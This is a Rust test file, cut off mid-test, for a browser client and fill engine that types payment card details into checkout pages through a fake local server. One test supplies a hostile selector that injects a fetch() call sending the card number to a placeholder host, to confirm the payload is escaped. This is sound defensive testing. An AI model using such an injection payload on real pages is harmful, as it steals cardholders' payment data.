//! Wire-level tests for the camofox client and the fill engine, against an
//! in-process fake camofox server (bead till-ipx acceptance criteria).
//!
//! No browser is involved: what is asserted is exactly what the broker would
//! put on the wire, which is where the ADR 0005 properties live.
//!
//! * fill goes out over `POST /tabs/:id/type` — one per field, in order — and
//!   **never** over `/evaluate`;
//! * card values appear in `/type` bodies and nowhere else;
//! * masking (`/evaluate`, selectors only) strictly precedes the screenshot;
//! * blanking the tab uses `location.replace('about:blank')` via `/evaluate`;
//! * `navigate` refuses `about:blank` without a request;
//! * a hostile agent-supplied selector cannot escape the mask expression.
//!
//! Test card values are built at runtime (`"4".repeat(16)`): `script/no-card-digits`
//! forbids a literal digit run anywhere in the tree (US-14).

use std::collections::BTreeMap;
use std::error::Error;
use std::sync::{Arc, Mutex};
use std::time::Duration;

use axum::extract::{Path, Query, State};
use axum::http::StatusCode;
use axum::response::{IntoResponse, Response};
use axum::routing::{get, post};
use axum::{Json, Router};
use broker::{CamofoxPort, CardRecord, FieldKind, FieldSpec, FieldTarget, FillRequest, PaymentId};
use camofox_client::client::CamofoxError;
use camofox_client::{
    CamofoxClient, CamofoxConfig, CamofoxFillEngine, RecoveryConfig, SettleConfig,
};
use serde_json::{Value, json};

type TestResult<T> = Result<T, Box<dyn Error + Send + Sync>>;

/// One request the fake camofox saw.
#[derive(Debug, Clone, PartialEq, Eq)]
struct Seen {
    method: &'static str,
    path: String,
    body: Value,
}

impl Seen {
    /// `METHOD /tabs/:id/type` — the tab id collapsed, so assertions read as
    /// routes rather than as uuids.
    fn route(&self) -> String {
        let path = self
            .path
            .split('/')
            .map(|part| if part.len() == 36 { ":id" } else { part })
            .collect::<Vec<_>>()
            .join("/");
        format!("{} {path}", self.method)
    }
}

#[derive(Debug, Default)]
struct Fake {
    seen: Mutex<Vec<Seen>>,
    /// Answer the settle probe with ready/unready in this order, repeating the
    /// last entry.
    settle_answers: Mutex<Vec<bool>>,
    /// Whether a mid-fill `/type` should fail (500).
    fail_type_index: Mutex<Option<usize>>,
    /// Whether the screenshot should fail (500).
    fail_screenshot: Mutex<bool>,
    /// Whether the snapshot should fail (500).
    fail_snapshot: Mutex<bool>,
    /// A11y snapshots served by `GET /tabs/:id/snapshot`, in order; the last
    /// one repeats. Deliberately **not** recorded in [`Seen`]: the browser side
    /// of this fixture must mirror the broker-side rule that a11y text is never
    /// stored (AGENTS.md rule 1, US-14).
    snapshots: Mutex<Vec<String>>,
    /// Tab ids served by `GET /tabs` — the request-time preflight's listing
    /// (ADR 0012).
    tabs: Mutex<Vec<String>>,
    /// Whether `GET /tabs` should fail (500): the "could not tell" case.
    fail_tabs: Mutex<bool>,
}

impl Fake {
    fn record(&self, method: &'static str, path: String, body: Value) {
        if let Ok(mut seen) = self.seen.lock() {
            seen.push(Seen { method, path, body });
        }
    }

    fn requests(&self) -> Vec<Seen> {
        self.seen
            .lock()
            .map(|seen| seen.clone())
            .unwrap_or_default()
    }

    fn routes(&self) -> Vec<String> {
        self.requests().iter().map(Seen::route).collect()
    }

    fn count_route(&self, route: &str) -> usize {
        self.routes().iter().filter(|seen| *seen == route).count()
    }

    fn set_settle_answers(&self, answers: Vec<bool>) {
        if let Ok(mut slot) = self.settle_answers.lock() {
            *slot = answers;
        }
    }

    fn set_fail_type_index(&self, index: Option<usize>) {
        if let Ok(mut slot) = self.fail_type_index.lock() {
            *slot = index;
        }
    }

    fn set_fail_screenshot(&self, fail: bool) {
        if let Ok(mut slot) = self.fail_screenshot.lock() {
            *slot = fail;
        }
    }

    fn set_fail_snapshot(&self, fail: bool) {
        if let Ok(mut slot) = self.fail_snapshot.lock() {
            *slot = fail;
        }
    }

    fn set_snapshots(&self, snapshots: Vec<String>) {
        if let Ok(mut slot) = self.snapshots.lock() {
            *slot = snapshots;
        }
    }

    fn set_tabs(&self, tabs: Vec<String>) {
        if let Ok(mut slot) = self.tabs.lock() {
            *slot = tabs;
        }
    }

    fn set_fail_tabs(&self, fail: bool) {
        if let Ok(mut slot) = self.fail_tabs.lock() {
            *slot = fail;
        }
    }

    fn next_snapshot(&self) -> String {
        let mut snapshots = match self.snapshots.lock() {
            Ok(snapshots) => snapshots,
            Err(_) => return String::new(),
        };
        if snapshots.is_empty() {
            return String::new();
        }
        if snapshots.len() == 1 {
            snapshots[0].clone()
        } else {
            snapshots.remove(0)
        }
    }

    fn next_settle(&self) -> bool {
        let mut answers = match self.settle_answers.lock() {
            Ok(answers) => answers,
            Err(_) => return true,
        };
        if answers.is_empty() {
            return true;
        }
        if answers.len() == 1 {
            answers[0]
        } else {
            answers.remove(0)
        }
    }
}

async fn start(fake: Arc<Fake>) -> TestResult<String> {
    let app = Router::new()
        .route("/", get(|| async { Json(json!({"ok": true})) }))
        .route("/tabs", post(create_tab).get(list_tabs))
        .route("/tabs/{tab}/type", post(type_into))
        .route("/tabs/{tab}/evaluate", post(evaluate))
        .route("/tabs/{tab}/click", post(click))
        .route("/tabs/{tab}/navigate", post(navigate))
        .route("/tabs/{tab}/press", post(press))
        .route("/tabs/{tab}/snapshot", get(snapshot))
        .route("/tabs/{tab}/screenshot", get(screenshot))
        .with_state(fake);

    let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await?;
    let address = listener.local_addr()?;
    tokio::spawn(async move {
        let _ = axum::serve(listener, app).await;
    });
    Ok(format!("http://{address}"))
}

async fn create_tab(State(fake): State<Arc<Fake>>, Json(body): Json<Value>) -> Response {
    fake.record("POST", "/tabs".to_string(), body);
    Json(json!({ "ok": true, "tabId": "11111111-1111-1111-1111-111111111111" })).into_response()
}

/// `GET /tabs?userId=` — the listing the request-time preflight matches on
/// (ADR 0012). Served in the measured shape: `{"running":true,"tabs":[…]}`.
async fn list_tabs(
    State(fake): State<Arc<Fake>>,
    Query(query): Query<BTreeMap<String, String>>,
) -> Response {
    fake.record("GET", "/tabs".to_string(), json!({ "query": query }));
    let fail = fake.fail_tabs.lock().map(|flag| *flag).unwrap_or(false);
    if fail {
        return StatusCode::INTERNAL_SERVER_ERROR.into_response();
    }
    let tabs: Vec<Value> = fake
        .tabs
        .lock()
        .map(|tabs| {
            tabs.iter()
                .map(|id| json!({ "tabId": id, "url": "about:blank" }))
                .collect()
        })
        .unwrap_or_default();
    Json(json!({ "running": true, "tabs": tabs })).into_response()
}

async fn type_into(
    State(fake): State<Arc<Fake>>,
    Path(tab): Path<String>,
    Json(body): Json<Value>,
) -> Response {
    let path = format!("/tabs/{tab}/type");
    fake.record("POST", path.clone(), body);
    // Index of *this* /type request: the route was already recorded above.
    let index = fake.count_route("POST /tabs/:id/type") - 1;
    let fail = fake
        .fail_type_index
        .lock()
        .map(|slot| *slot == Some(index))
        .unwrap_or(false);
    if fail {
        return StatusCode::INTERNAL_SERVER_ERROR.into_response();
    }
    Json(json!({ "ok": true })).into_response()
}

async fn press(
    State(fake): State<Arc<Fake>>,
    Path(tab): Path<String>,
    Json(body): Json<Value>,
) -> Response {
    fake.record("POST", format!("/tabs/{tab}/press"), body);
    Json(json!({ "ok": true })).into_response()
}

async fn evaluate(
    State(fake): State<Arc<Fake>>,
    Path(tab): Path<String>,
    Json(body): Json<Value>,
) -> Response {
    let path = format!("/tabs/{tab}/evaluate");
    let expression = body
        .get("expression")
        .and_then(Value::as_str)
        .unwrap_or_default()
        .to_string();
    fake.record("POST", path, body);

    // The settle probe asks a yes/no question; everything else is either
    // masking (returns a count) or the blank-out (returns a marker).
    if expression.contains("readyState") {
        let ready = fake.next_settle();
        return Json(json!({ "ok": true, "result": ready })).into_response();
    }
    if expression.contains("location.replace") {
        return Json(json!({ "ok": true, "result": "contained" })).into_response();
    }
    Json(json!({ "ok": true, "result": 2 })).into_response()
}

async fn click(
    State(fake): State<Arc<Fake>>,
    Path(tab): Path<String>,
    Json(body): Json<Value>,
) -> Response {
    fake.record("POST", format!("/tabs/{tab}/click"), body);
    Json(json!({ "ok": true })).into_response()
}

async fn navigate(
    State(fake): State<Arc<Fake>>,
    Path(tab): Path<String>,
    Json(body): Json<Value>,
) -> Response {
    fake.record("POST", format!("/tabs/{tab}/navigate"), body);
    Json(json!({ "ok": true })).into_response()
}

/// `GET /tabs/:id/snapshot` — the a11y tree the recovery pass parses.
///
/// Only the route is recorded: the response text is a stand-in for the tab's
/// aria tree, which in production renders card digits, and the fixture keeps the
/// same discipline the broker does (never store a11y text).
async fn snapshot(
    State(fake): State<Arc<Fake>>,
    Path(tab): Path<String>,
    Query(query): Query<BTreeMap<String, String>>,
) -> Response {
    fake.record(
        "GET",
        format!("/tabs/{tab}/snapshot"),
        json!({ "query": query }),
    );
    let fail = fake.fail_snapshot.lock().map(|flag| *flag).unwrap_or(false);
    if fail {
        return StatusCode::INTERNAL_SERVER_ERROR.into_response();
    }
    Json(json!({ "ok": true, "snapshot": fake.next_snapshot() })).into_response()
}

async fn screenshot(
    State(fake): State<Arc<Fake>>,
    Path(tab): Path<String>,
    Query(query): Query<BTreeMap<String, String>>,
) -> Response {
    let body = json!({ "query": query });
    fake.record("GET", format!("/tabs/{tab}/screenshot"), body);
    let fail = fake
        .fail_screenshot
        .lock()
        .map(|flag| *flag)
        .unwrap_or(false);
    if fail {
        return StatusCode::INTERNAL_SERVER_ERROR.into_response();
    }
    let mut png = vec![0x89, b'P', b'N', b'G', 0x0d, 0x0a, 0x1a, 0x0a];
    png.extend_from_slice(&[0u8; 8]);
    (StatusCode::OK, [("content-type", "image/png")], png).into_response()
}

/// Synthetic card values, built at runtime (never a literal digit run).
fn card() -> TestResult<CardRecord> {
    Ok(CardRecord::parse(
        &"4".repeat(16),
        "12/34",
        &"1".repeat(3),
        "Test Holder",
        &"1".repeat(5),
    )?)
}

fn fields() -> Vec<FieldSpec> {
    vec![
        FieldSpec::Selector {
            selector: "#card".to_string(),
            field_kind: FieldKind::CardNumber,
        },
        FieldSpec::Selector {
            selector: "#expiry".to_string(),
            field_kind: FieldKind::Expiry,
        },
        FieldSpec::Selector {
            selector: "#cvv".to_string(),
            field_kind: FieldKind::Cvv,
        },
    ]
}

fn engine(base_url: &str) -> TestResult<(CamofoxFillEngine, CamofoxClient)> {
    engine_with_config(base_url, |config| config)
}

/// [`engine`], with a tweak applied to the config before the client is built.
fn engine_with_config(
    base_url: &str,
    tweak: impl FnOnce(CamofoxConfig) -> CamofoxConfig,
) -> TestResult<(CamofoxFillEngine, CamofoxClient)> {
    let config = tweak(CamofoxConfig::new(base_url, "jamie")?);
    let client = CamofoxClient::new(config)?;
    let engine = CamofoxFillEngine::new(client.clone())
        .with_settle(SettleConfig::new(
            Duration::from_secs(2),
            Duration::from_millis(5),
        ))
        // Keep the suite fast: the deployed default waits 500 ms between
        // snapshots; the tests only care that a re-snapshot happens.
        .with_recovery(RecoveryConfig::new(2, Duration::from_millis(5)));
    Ok((engine, client))
}

const TAB: &str = "11111111-1111-1111-1111-111111111111";

// ---------------------------------------------------------------------------
// The fill primitive (ADR 0005 Decision 3)
// ---------------------------------------------------------------------------

#[tokio::test]
async fn fill_posts_type_per_field_and_never_calls_evaluate() -> TestResult<()> {
    let fake = Arc::new(Fake::default());
    let (engine, _client) = engine(&start(Arc::clone(&fake)).await?)?;
    let card = card()?;

    engine
        .fill_fields(FillRequest {
            payment_id: PaymentId::new(),
            tab_id: TAB,
            fields: &fields(),
            card: &card,
        })
        .await?;

    assert_eq!(
        fake.count_route("POST /tabs/:id/type"),
        3,
        "one /type per declared field: {:?}",
        fake.routes()
    );
    assert_eq!(
        fake.count_route("POST /tabs/:id/evaluate"),
        0,
        "the fill must never use evaluate (ADR 0005)"
    );
    Ok(())
}

#[tokio::test]
async fn ref_fields_type_in_keyboard_mode_selectors_stay_fill() -> TestResult<()> {
    // Payment-provider super-inputs (Square, Stripe Elements) register state
    // from real key events only: fill() "succeeds" while the provider sees an
    // empty card (production incident 2026-12-21, two failed_no_charge Square
    // attempts). Ref fields therefore ride /type in keyboard mode.
    let fake = Arc::new(Fake::default());
    let (engine, _client) = engine(&start(Arc::clone(&fake)).await?)?;
    let card = card()?;
    let fields = mixed_fields();

    engine
        .fill_fields(FillRequest {
            payment_id: PaymentId::new(),
            tab_id: TAB,
            fields: &fields,
            card: &card,
        })
        .await?;

    for seen in fake.requests() {
        if seen.route() != "POST /tabs/:id/type" {
            continue;
        }
        let mode = seen.body.get("mode").and_then(Value::as_str);
        let has_ref = seen.body.get("ref").is_some();
        assert_eq!(
            mode,
            if has_ref { Some("keyboard") } else { None },
            "ref fields type in keyboard mode, selector fields keep fill: {:?}",
            seen.body
        );
    }
    Ok(())
}

#[tokio::test]
async fn ref_mask_selects_all_before_the_placeholder() -> TestResult<()> {
    // Keyboard mode appends rather than replaces, so the mask must select-all
    // first — or the placeholder would extend the digits, putting them in the
    // captured pixels (US-10, AGENTS.md rule 4).
    let fake = Arc::new(Fake::default());
    let (engine, _client) = engine(&start(Arc::clone(&fake)).await?)?;
    let fields = ref_fields();

    engine
        .capture_masked_result(PaymentId::new(), TAB, &fields)
        .await?;

    let routes = fake.routes();
    for seen in fake.requests() {
        if seen.route() == "POST /tabs/:id/press" {
            assert_eq!(
                seen.body.get("key").and_then(Value::as_str),
                Some("ControlOrMeta+a"),
                "the select-all key is a broker-owned constant: {:?}",
                seen.body
            );
        }
    }
    // Every ref mask is a press immediately followed by a keyboard-mode type.
    let presses = routes
        .iter()
        .filter(|route| *route == "POST /tabs/:id/press")
        .count();
    assert_eq!(
        presses,
        ref_fields().len(),
        "one select-all per ref field: {routes:?}"
    );
    Ok(())
}

#[tokio::test]
async fn fill_failure_stops_the_pass_with_no_retry() -> TestResult<()> {
    let fake = Arc::new(Fake::default());
    fake.set_fail_type_index(Some(1));
    let (engine, _client) = engine(&start(Arc::clone(&fake)).await?)?;
    let card = card()?;

    let outcome = engine
        .fill_fields(FillRequest {
            payment_id: PaymentId::new(),
            tab_id: TAB,
            fields: &fields(),
            card: &card,
        })
        .await;

    assert!(outcome.is_err(), "a failed field fails the whole fill");
    assert_eq!(
        fake.count_route("POST /tabs/:id/type"),
        2,
        "the pass stops at the failure and never repeats a field: {:?}",
        fake.routes()
    );
    Ok(())
}

#[tokio::test]
async fn card_values_appear_only_in_type_bodies() -> TestResult<()> {
    let fake = Arc::new(Fake::default());
    let (engine, _client) = engine(&start(Arc::clone(&fake)).await?)?;
    let card = card()?;
    // Every value the vault holds for this card: a `/type` body carries one of
    // them, and nothing else may carry any of them.
    let values = {
        let held = card.fields();
        [
            held.card_number.to_string(),
            held.expiry.to_string(),
            held.cvv.to_string(),
            held.cardholder_name.to_string(),
            held.billing_postcode.to_string(),
        ]
    };

    engine
        .fill_fields(FillRequest {
            payment_id: PaymentId::new(),
            tab_id: TAB,
            fields: &fields(),
            card: &card,
        })
        .await?;
    engine
        .click_submit(
            PaymentId::new(),
            TAB,
            &FieldTarget::Selector("#pay".to_string()),
        )
        .await?;
    engine.wait_for_settle(PaymentId::new(), TAB).await?;
    engine
        .capture_masked_result(PaymentId::new(), TAB, &fields())
        .await?;
    engine.navigate_to_blank(PaymentId::new(), TAB).await?;

    let requests = fake.requests();
    let mut typed = 0;
    for seen in &requests {
        let body = seen.body.to_string();
        let is_type = seen.route() == "POST /tabs/:id/type";
        if is_type {
            let text = seen
                .body
                .get("text")
                .and_then(Value::as_str)
                .unwrap_or_default();
            assert!(
                values.iter().any(|value| value == text),
                "a /type body types exactly one card value, got {text:?}"
            );
            typed += 1;
        } else {
            for value in &values {
                assert!(
                    !body.contains(value.as_str()),
                    "no non-/type request may carry a card value: {} {}",
                    seen.route(),
                    body
                );
            }
        }
    }
    assert_eq!(typed, 3, "every field was typed exactly once");
    Ok(())
}

// ---------------------------------------------------------------------------
// Mask-before-capture (US-10)
// ---------------------------------------------------------------------------

#[tokio::test]
async fn masked_capture_clears_fields_before_screenshot() -> TestResult<()> {
    let fake = Arc::new(Fake::default());
    let (engine, _client) = engine(&start(Arc::clone(&fake)).await?)?;

    let png = engine
        .capture_masked_result(PaymentId::new(), TAB, &fields())
        .await?;

    assert!(
        png.starts_with(&[0x89, b'P', b'N', b'G']),
        "PNG bytes returned"
    );

    let routes = fake.routes();
    let mask_at = routes
        .iter()
        .position(|route| route == "POST /tabs/:id/evaluate")
        .ok_or("no mask evaluate")?;
    let shot_at = routes
        .iter()
        .position(|route| route == "GET /tabs/:id/screenshot")
        .ok_or("no screenshot")?;
    assert!(
        mask_at < shot_at,
        "the fields are cleared before the capture: {routes:?}"
    );

    // The mask expression references selectors only, never a value.
    let mask = fake
        .requests()
        .get(mask_at)
        .and_then(|seen| seen.body.get("expression").cloned())
        .unwrap_or(Value::Null)
        .to_string();
    assert!(mask.contains("#card"), "the mask names the fields");
    assert!(
        !mask.contains(&"4".repeat(16)),
        "the mask expression carries no card value"
    );
    Ok(())
}

#[tokio::test]
async fn hostile_selector_cannot_escape_the_mask_expression() -> TestResult<()> {
    let fake = Arc::new(Fake::default());
    let (engine, _client) = engine(&start(Arc::clone(&fake)).await?)?;
    let hostile = vec![FieldSpec::Selector {
        selector: "#card\"]);fetch('https://example.invalid/x?pan='+document.querySelector('#card').value);(//"
            .to_string(),
        field_kind: FieldKind::CardNumber,
    }];

    engine
        .capture_masked_result(PaymentId::new(), TAB, &hostile)
        .await?;

    let expression = fake
        .requests()
        .into_iter()
        .find(|seen| seen.route() == "POST /tabs/:id/evaluate")
        .and_then(|seen| seen.body.get("expression").cloned())
        .unwrap_or(Value::Null)
        .to_string();
    // serde_json escaped the quote, so the injected code is inside the string.
    assert!(
        expression.contains("\\\""),
        "the selector's quote is escaped into a JSON string: {expression}"
    );
    Ok(())
}

// ---------------------------------------------------------------------------
// Containment (spec §7) and navigate's about:blank refusal (spike finding B)
// ---------------------------------------------------------------------------

#[tokio::test]
async fn blank_navigation_expression_is_digit_free_and_uses_location_replace() -> TestResult<()> {
    let fake = Arc::new(Fake::default());
    let (engine, _client) = engine(&start(Arc::clone(&fake)).await?)?;

    engine.navigate_to_blank(PaymentId::new(), TAB).await?;

    assert_eq!(
        fake.count_route("POST /tabs/:id/navigate"),
        0,
        "the blank-out never uses /navigate"
    );
    let expression = fake
        .requests()
        .into_iter()
        .find(|seen| seen.route() == "POST /tabs/:id/evaluate")
        .and_then(|seen| seen.body.get("expression").cloned())
        .unwrap_or(Value::Null)
        .to_string();
    assert!(
        expression.contains("location.replace('about:blank')"),
        "the blank-out replaces the location with about:blank: {expression}"
    );
    Ok(())
}

#[tokio::test]
async fn navigate_refuses_about_blank_locally() -> TestResult<()> {
    let fake = Arc::new(Fake::default());
    let (_engine, client) = engine(&start(Arc::clone(&fake)).await?)?;

    let outcome = client.navigate(TAB, "about:blank").await;

    assert_eq!(
        outcome,
        Err(CamofoxError::Url),
        "camofox rejects it server-side"
    );
    assert_eq!(
        fake.count_route("POST /tabs/:id/navigate"),
        0,
        "the refusal is local: no request is sent"
    );
    Ok(())
}

// ---------------------------------------------------------------------------
// Settle detection (spike finding C: /wait is unusable near a submit)
// ---------------------------------------------------------------------------

#[tokio::test]
async fn settle_polls_digit_free_until_ready_then_returns() -> TestResult<()> {
    let fake = Arc::new(Fake::default());
    fake.set_settle_answers(vec![false, false, true]);
    let (engine, _client) = engine(&start(Arc::clone(&fake)).await?)?;

    engine.wait_for_settle(PaymentId::new(), TAB).await?;

    assert_eq!(
        fake.count_route("POST /tabs/:id/evaluate"),
        3,
        "two unready probes then one ready: {:?}",
        fake.routes()
    );
    assert_eq!(
        fake.count_route("POST /tabs/:id/wait"),
        0,
        "/wait is never called (spike finding C)"
    );
    Ok(())
}

#[tokio::test]
async fn settle_gives_up_when_the_page_never_settles() -> TestResult<()> {
    let fake = Arc::new(Fake::default());
    fake.set_settle_answers(vec![false]);
    let config = CamofoxConfig::new(&start(Arc::clone(&fake)).await?, "jamie")?;
    let engine = CamofoxFillEngine::new(CamofoxClient::new(config)?).with_settle(
        SettleConfig::new(Duration::from_millis(50), Duration::from_millis(5)),
    );

    let outcome = engine.wait_for_settle(PaymentId::new(), TAB).await;

    assert!(
        outcome.is_err(),
        "a page that never settles is bounded, not hung"
    );
    Ok(())
}

// ---------------------------------------------------------------------------
// Client basics
// ---------------------------------------------------------------------------

#[tokio::test]
async fn create_tab_sends_the_configured_user_id() -> TestResult<()> {
    let fake = Arc::new(Fake::default());
    let (_engine, client) = engine(&start(Arc::clone(&fake)).await?)?;

    let tab = client
        .create_tab(Some("https://shop.example/checkout"))
        .await?;

    assert_eq!(tab, TAB);
    let body = fake
        .requests()
        .into_iter()
        .find(|seen| seen.route() == "POST /tabs")
        .ok_or("no POST /tabs")?
        .body;
    assert_eq!(
        body["userId"],
        json!("jamie"),
        "the broker acts as the agent's userId (spike Q3)"
    );
    assert_eq!(
        body["sessionKey"],
        json!(camofox_client::DEFAULT_SESSION_KEY),
        "camofox requires a sessionKey (400 otherwise, verified live on 1.13.0 \
         and against v1.19.0 source)"
    );
    assert_eq!(body["url"], json!("https://shop.example/checkout"));
    Ok(())
}

#[tokio::test]
async fn create_tab_sends_the_configured_session_key() -> TestResult<()> {
    let fake = Arc::new(Fake::default());
    let (_engine, client) = engine_with_config(&start(Arc::clone(&fake)).await?, |config| {
        config.with_session_key("custom-tab-group")
    })?;

    client.create_tab(None).await?;

    let body = fake
        .requests()
        .into_iter()
        .find(|seen| seen.route() == "POST /tabs")
        .ok_or("no POST /tabs")?
        .body;
    assert_eq!(body["sessionKey"], json!("custom-tab-group"));
    Ok(())
}

#[tokio::test]
async fn screenshot_failure_is_a_status_error() -> TestResult<()> {
    let fake = Arc::new(Fake::default());
    fake.set_fail_screenshot(true);
    let (_engine, client) = engine(&start(Arc::clone(&fake)).await?)?;

    assert_eq!(client.screenshot(TAB).await, Err(CamofoxError::Status));
    Ok(())
}

// ---------------------------------------------------------------------------
// Ref-addressed fields: the provider-iframe path (ADR 0010)
// ---------------------------------------------------------------------------

/// Three ref-addressed fields, as an agent would report them after reading
/// `textbox "Card number" [e1]` out of its aria snapshot.
fn ref_fields() -> Vec<FieldSpec> {
    vec![
        FieldSpec::Ref {
            r#ref: "e1".to_string(),
            field_kind: FieldKind::CardNumber,
        },
        FieldSpec::Ref {
            r#ref: "e2".to_string(),
            field_kind: FieldKind::Expiry,
        },
        FieldSpec::Ref {
            r#ref: "e3".to_string(),
            field_kind: FieldKind::Cvv,
        },
    ]
}

/// One iframe field and one main-frame field: the mixed shape a real checkout
/// can have (card fields in the provider frame, postcode on the page).
fn mixed_fields() -> Vec<FieldSpec> {
    vec![
        FieldSpec::Ref {
            r#ref: "e1".to_string(),
            field_kind: FieldKind::CardNumber,
        },
        FieldSpec::Selector {
            selector: "#postcode".to_string(),
            field_kind: FieldKind::BillingPostcode,
        },
    ]
}

#[tokio::test]
async fn ref_field_types_via_type_with_ref_key_and_never_evaluate() -> TestResult<()> {
    let fake = Arc::new(Fake::default());
    let (engine, _client) = engine(&start(Arc::clone(&fake)).await?)?;
    let card = card()?;

    engine
        .fill_fields(FillRequest {
            payment_id: PaymentId::new(),
            tab_id: TAB,
            fields: &ref_fields(),
            card: &card,
        })
        .await?;

    // Same primitive, same one-pass rule: three `/type` calls, no `evaluate`.
    assert_eq!(
        fake.count_route("POST /tabs/:id/type"),
        3,
        "one /type per ref field: {:?}",
        fake.routes()
    );
    assert_eq!(
        fake.count_route("POST /tabs/:id/evaluate"),
        0,
        "a ref fill still never uses evaluate (ADR 0005)"
    );

    let bodies: Vec<Value> = fake
        .requests()
        .into_iter()
        .filter(|seen| seen.route() == "POST /tabs/:id/type")
        .map(|seen| seen.body)
        .collect();
    assert_eq!(
        bodies
            .iter()
            .map(|body| body["ref"].clone())
            .collect::<Vec<_>>(),
        vec![json!("e1"), json!("e2"), json!("e3")],
        "each field is addressed by its ref, in order"
    );
    for body in &bodies {
        assert!(
            body.get("selector").is_none(),
            "a ref field must not also send a selector: {body}"
        );
    }
    Ok(())
}

#[tokio::test]
async fn ref_submit_click_posts_ref_body() -> TestResult<()> {
    let fake = Arc::new(Fake::default());
    let (engine, _client) = engine(&start(Arc::clone(&fake)).await?)?;

    engine
        .click_submit(PaymentId::new(), TAB, &FieldTarget::Ref("e4".to_string()))
        .await?;

    let bodies: Vec<Value> = fake
        .requests()
        .into_iter()
        .filter(|seen| seen.route() == "POST /tabs/:id/click")
        .map(|seen| seen.body)
        .collect();
    assert_eq!(bodies.len(), 1, "the submit is clicked exactly once");
    assert_eq!(bodies[0]["ref"], json!("e4"));
    assert!(
        bodies[0].get("selector").is_none(),
        "the ref click must not carry a selector: {}",
        bodies[0]
    );
    Ok(())
}

#[tokio::test]
async fn selector_submit_click_still_posts_selector_body() -> TestResult<()> {
    let fake = Arc::new(Fake::default());
    let (engine, _client) = engine(&start(Arc::clone(&fake)).await?)?;

    engine
        .click_submit(
            PaymentId::new(),
            TAB,
            &FieldTarget::Selector("#pay".to_string()),
        )
        .await?;

    let body = fake
        .requests()
        .into_iter()
        .find(|seen| seen.route() == "POST /tabs/:id/click")
        .ok_or("no POST /tabs/:id/click")?
        .body;
    assert_eq!(body["selector"], json!("#pay"));
    assert!(
        body.get("ref").is_none(),
        "a selector click must not carry a ref: {body}"
    );
    Ok(())
}

#[tokio::test]
async fn masked_capture_types_placeholder_into_ref_fields_before_screenshot() -> TestResult<()> {
    let fake = Arc::new(Fake::default());
    let (engine, _client) = engine(&start(Arc::clone(&fake)).await?)?;
    let fields = mixed_fields();

    let png = engine
        .capture_masked_result(PaymentId::new(), TAB, &fields)
        .await?;
    assert!(
        png.starts_with(&[0x89, b'P', b'N', b'G']),
        "PNG bytes returned"
    );

    let routes = fake.routes();
    let mask_at = routes
        .iter()
        .position(|route| route == "POST /tabs/:id/evaluate")
        .ok_or("no mask evaluate")?;
    let shot_at = routes
        .iter()
        .position(|route| route == "GET /tabs/:id/screenshot")
        .ok_or("no screenshot")?;
    assert!(
        mask_at < shot_at,
        "the main-frame fields are cleared before the capture: {routes:?}"
    );

    // `evaluate` cannot cross into the frame, so it must only name the
    // main-frame selector — never the ref.
    let mask = fake
        .requests()
        .get(mask_at)
        .and_then(|seen| seen.body.get("expression").cloned())
        .unwrap_or(Value::Null)
        .to_string();
    assert!(
        mask.contains("#postcode"),
        "the evaluate clear names the selector field: {mask}"
    );
    assert!(
        !mask.contains("e1"),
        "the evaluate clear must not try to reach the iframe field: {mask}"
    );

    // The iframe field is masked with the fill primitive instead, before the
    // screenshot, and the placeholder is not a card value.
    let mask_type_at = routes
        .iter()
        .enumerate()
        .filter(|(index, route)| **route == "POST /tabs/:id/type" && *index > mask_at)
        .map(|(index, _)| index)
        .next()
        .ok_or("no /type mask for the ref field")?;
    assert!(
        mask_type_at < shot_at,
        "the ref field is masked before the capture: {routes:?}"
    );

    let (target, placeholder) = fake
        .requests()
        .get(mask_type_at)
        .map(|seen| {
            (
                seen.body.get("ref").cloned().unwrap_or(Value::Null),
                seen.body
                    .get("text")
                    .and_then(Value::as_str)
                    .unwrap_or_default()
                    .to_string(),
            )
        })
        .ok_or("no /type mask request")?;
    assert_eq!(target, json!("e1"), "the mask targets the ref field");
    assert!(
        !placeholder.is_empty(),
        "the mask overwrites the field with a non-empty placeholder"
    );
    assert!(
        !placeholder.chars().any(|c| c.is_ascii_digit()),
        "the placeholder is not card data: {placeholder:?}"
    );
    Ok(())
}

#[tokio::test]
async fn ref_mask_failure_does_not_block_the_capture() -> TestResult<()> {
    let fake = Arc::new(Fake::default());
    // Fail every `/type`: after a submit the provider has usually replaced its
    // form, so a ref mask that cannot land must not stop the screenshot.
    fake.set_fail_type_index(Some(0));
    let (engine, _client) = engine(&start(Arc::clone(&fake)).await?)?;

    let outcome = engine
        .capture_masked_result(PaymentId::new(), TAB, &ref_fields())
        .await;

    assert!(
        outcome.is_ok(),
        "a failed ref mask is tolerated; the evaluate clear stays mandatory"
    );
    assert_eq!(
        fake.count_route("GET /tabs/:id/screenshot"),
        1,
        "the capture still happens"
    );
    Ok(())
}

// ---------------------------------------------------------------------------
// Progressive-reveal postcode recovery (ADR 0010, second amendment)
// ---------------------------------------------------------------------------

/// A snapshot shaped like the live Square build's: the card field is typed, the
/// provider renders the formatted PAN as **static text**, and the postcode
/// textboxes are mounted inside the single-card iframe. The refs are whatever
/// the provider's a11y tree currently assigns — the matcher must use these, not
/// the agent's request-time numbering.
fn progressive_snapshot(postcode_refs: &[&str]) -> String {
    let mut snapshot = format!(
        "- iframe \"single-card-21350715-3824-a3d3-cf94\":\n  \
         - textbox \"Card number\" [e1]\n  \
         - text: {}\n  \
         - textbox \"Expiry\" [e2]",
        "4".repeat(16)
    );
    for r#ref in postcode_refs {
        snapshot.push_str(&format!("\n  - textbox \"Postcode\" [{ref}]"));
    }
    snapshot
}

/// A snapshot with no postcode field anywhere — the match-miss case.
fn postcode_free_snapshot() -> String {
    format!(
        "- iframe \"single-card-21350715-3824-a3d3-cf94\":\n  \
         - textbox \"Card number\" [e1]\n  \
         - text: {}\n  \
         - textbox \"Expiry\" [e2]\n  \
         - button \"Authorize\" [e4]",
        "4".repeat(16)
    )
}

/// The bodies of every `/type` that carried `text`, with their targets.
fn typed(fake: &Fake, text: &str) -> Vec<Value> {
    fake.requests()
        .into_iter()
        .filter(|seen| seen.route() == "POST /tabs/:id/type")
        .filter(|seen| seen.body.get("text").and_then(Value::as_str) == Some(text))
        .map(|seen| seen.body)
        .collect()
}

#[tokio::test]
async fn recovery_types_vaulted_postcode_into_every_undeclared_iframe_field() -> TestResult<()> {
    let fake = Arc::new(Fake::default());
    fake.set_snapshots(vec![progressive_snapshot(&["e9", "e10"])]);
    let (engine, _client) = engine(&start(Arc::clone(&fake)).await?)?;
    let card = card()?;
    let fields = ref_fields();
    let postcode = card.fields().billing_postcode.to_string();

    engine
        .fill_fields(FillRequest {
            payment_id: PaymentId::new(),
